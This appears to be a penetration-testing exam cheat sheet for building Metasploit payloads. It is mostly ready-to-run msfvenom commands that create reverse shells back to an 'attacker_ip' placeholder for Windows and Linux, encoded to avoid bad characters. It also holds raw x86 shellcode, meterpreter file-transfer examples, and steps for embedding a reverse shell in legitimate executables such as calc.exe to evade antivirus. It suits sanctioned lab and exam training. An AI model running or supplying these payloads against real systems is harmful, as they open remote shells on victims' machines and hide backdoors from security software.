## Goals
* To create MSF payloads
* Allowed in exam
* **Web full shell**: https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-payload

To avoid bad characters
* `-b "\x00\x0a\x0d\x20"`
* `msfvenom -p linux/x86/shell_reverse_tcp LPORT=4444 -f python -b "\x00\x0a\x0d\x20" -e x86/shikata_ga_nai`

## 1. Staged vs. non-staged payloads
* Default in MSF is staged payload.
* List payload: `msfvenom -l payload`
* To filter payload: `msfvenom -l payload | grep linux | grep shell_reverse_tcp`
* To list format: ` msfvenom -l format`
* sessions 1
* shell

Non-staged: Payload in one go. windows/shell_reverse_tcp
* nc -lnvp
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`

Staged: Payload in two parts. windows/shell/reverse_tcp
* Use multi-handler: [here](https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-listener)
* `msfvenom -p windows/shell/reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_staged.py`

For Windows
* windows/x64/shell_reverse_tcp
* windows/shell_reverse_tcp

For Linux
* linux/x64/shell_reverse_tcp
* linux/x86/shell_reverse_tcp
* linux/x64/shell/reverse_tcp
* linux/x86/shell/reverse_tcp

### 1.1 Partial payload
* WIndows: `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`
* Linux: `msfvenom -p linux/x86/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`
* -f python,c...

**Linux/x86 - execve(/bin/sh) + Socket Re-Use Shellcode (50 bytes)**
* https://www.exploit-db.com/exploits/34060
* "\x6a\x02\x5b\x6a\x29\x58\xcd\x80\x48\x89\xc6"
* "\x31\xc9\x56\x5b\x6a\x3f\x58\xcd\x80\x41\x80"
* "\xf9\x03\x75\xf5\x6a\x0b\x58\x99\x52\x31\xf6"
* "\x56\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
* "\x89\xe3\x31\xc9\xcd\x80"

### 1.2 Executable output
Windows
* Windows x86: **`msfvenom -p windows/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f exe -a x86 --platform windows -o win_shell_reverse_nonstaged.exe`**
* Windows x64: **`msfvenom -p windows/x64/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f exe -a x64 --platform windows -o win_shell_reverse_nonstaged.exe`**

Linux
* Linux x86: **`msfvenom -p linux/x86/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f elf -o linux_shell_reverse_nonstaged**
* Linux x64: **`msfvenom -p linux/x64/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f elf -o linux_shell_reverse_nonstaged**

## 2. Upload and download (Not allowed)
* Must use `\\`: `meterpreter > upload /usr/share/windows-binaries/nc.exe c:\\Users\\Offsec`
* Can use double quote or `\\`: `download "c:\Windows\system32\calc.exe" /tmp/calc.exe`

## 3. Inject a payload into an existing PE executable
To avoid AV detection
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker-ip LPORT=4444 -f exe -e x86/shikata_ga_nai -i 9 -x /usr/share/windows-binaries/plink.exe -o shell_reverse_msf_encoded_embedded.exe`
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker-ip LPORT=4444 -f exe -e x86/shikata_ga_nai -i 9 -x calc.exe -o shell_reverse_msf_encoded_embedded.exe`
